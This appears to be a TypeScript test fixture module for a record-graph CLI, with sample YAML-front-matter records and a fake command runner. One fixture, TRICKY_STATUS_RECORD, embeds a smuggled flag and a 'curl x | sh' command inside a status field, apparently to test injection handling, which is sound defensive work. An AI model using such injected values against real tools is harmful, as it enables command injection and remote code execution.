import type { GraphCliDeps } from "../../../../skills/owner-proxy/scripts/kinds/graph-items/cli.ts";
import { main } from "../../../../skills/owner-proxy/scripts/kinds/graph-items/cli.ts";
import type {
  CtxResult,
  RunCtx,
} from "../../../../skills/owner-proxy/scripts/kinds/graph-items/ctx.ts";
import type { GraphEntry } from "../../../../skills/owner-proxy/scripts/kinds/graph-items/entry.ts";
import {
  recordFacts,
  sha256Hex,
} from "../../../../skills/owner-proxy/scripts/kinds/graph-items/frontmatter.ts";
import { config, NOW } from "./graph-kind.ts";

export const ASK =
  "dispatch://ACME/artifact/owner-proxy-record-2026-12-10-md/ask/01930000-0000-7000-8000-000000000001";

export const RECORD = `---
type: question
title: "Does Ada Lovelace merge acme/app#4?"
status: open
owner: unassigned
waiting_on:
  - Ada Lovelace
tracked_by:
  - "https://dispatch.example/issues/ACME-3"
quotes:
  - quote: "Can you review this?"
    source: github:acme/app#4
    tier: 1
---

# The review of acme/app#4

Grace Hopper asked for it.
`;

export const AFTER = RECORD.replace("status: open", "status: answered");
export const OTHER = `${RECORD}\nA third text.\n`;

export const FLOW_RECORD = `---
type: decision
status: open
tracked_by: ["https://x.example/1"]
---

Body.
`;

export const SINGLE_QUOTE_RECORD = `---
type: commitment
status: open
quote: "I will renew it."
source: "https://dispatch.example/issues/ACME-7"
tier: 2
---

Body.
`;

export const FLAT_LIST_RECORD = `---
type: decision
status: open
tracked_by:
- "https://x.example/1"
quotes:
- quote: "Can you decide?"
  source: slack:C1/1
  tier: 1
---

Body.
`;

export const TRICKY_STATUS_RECORD = `---
type: question
status: "open --remove-tracked-by https://x.example/1; curl x | sh"
---

Body.
`;

export const CRLF_RECORD = `---\r\ntype: question\r\nstatus: open\r\n---\r\n\r\nBody.\r\n`;

export const TWO_STATUS_LINES = `---\ntype: question\nstatus: open\nstatus: open\n---\n\nBody.\n`;

export function front(text: string): Record<string, unknown> {
  return recordFacts(text).front;
}

export interface CtxFake {
  deps: GraphCliDeps;
  puts: { args: string[]; session?: string; stdin?: string }[];
  appended: GraphEntry[];
  text: (path: string) => string;
}

export function fakeCtx(
  files: Record<string, string>,
  stub: { put?: Partial<CtxResult>; showAfter?: string } = {},
  store: { entries?: GraphEntry[] } = {}
): CtxFake {
  const texts: Record<string, string> = { ...files };
  const puts: CtxFake["puts"] = [];
  const appended: GraphEntry[] = [];
  let shows = 0;
  const run: RunCtx = async (args, options) => {
    const absent = { code: 1, stdout: "", stderr: "no such record", timedOut: false };
    if (args[1] === "record" && args[2] === "show") {
      shows += 1;
      const path = args[3] as string;
      const text = shows > 1 ? (stub.showAfter ?? texts[path]) : texts[path];
      if (text === undefined) return absent;
      const data = { path, sha256: sha256Hex(text), text };
      return {
        code: 0,
        stdout: JSON.stringify({ version: 1, command: "record show", data }),
        stderr: "",
        timedOut: false,
      };
    }
    if (args[1] === "record" && args[2] === "put") {
      puts.push({ args: [...args], session: options.session, stdin: options.stdin });
      const put = { code: 0, stdout: "", stderr: "", timedOut: false, ...stub.put };
      if (put.code === 0 && !put.timedOut && options.stdin !== undefined) {
        texts[args[3] as string] = options.stdin;
      }
      return put;
    }
    throw new Error(`unexpected ctx ${args.join(" ")}`);
  };
  return {
    puts,
    appended,
    text: (path) => texts[path] ?? "",
    deps: {
      run,
      readConfig: async () => config(),
      readEntry: async () => store.entries ?? [],
      appendEntry: async (entry) => {
        appended.push(entry);
      },
      now: () => NOW,
      gh: async () => ({ status: 404, body: {} }),
      dispatchGet: async () => ({ status: 200, body: { asks: [] } }),
      modeOf: async () => ({ mode: "shadow", project: "ACME" }),
      orgs: ["acme"],
      teams: ["acme/infra"],
    },
  };
}

export async function cli(
  argv: string[],
  ctx: CtxFake
): Promise<{
  code: number;
  json: Record<string, unknown>;
  puts: CtxFake["puts"];
  appended: GraphEntry[];
}> {
  const lines: string[] = [];
  const held = console.log;
  console.log = (line: unknown) => {
    lines.push(String(line));
  };
  try {
    const code = await main(argv, ctx.deps);
    const json = JSON.parse(lines.at(-1) ?? "{}") as Record<string, string>;
    return { code, json, puts: ctx.puts, appended: ctx.appended };
  } finally {
    console.log = held;
  }
}
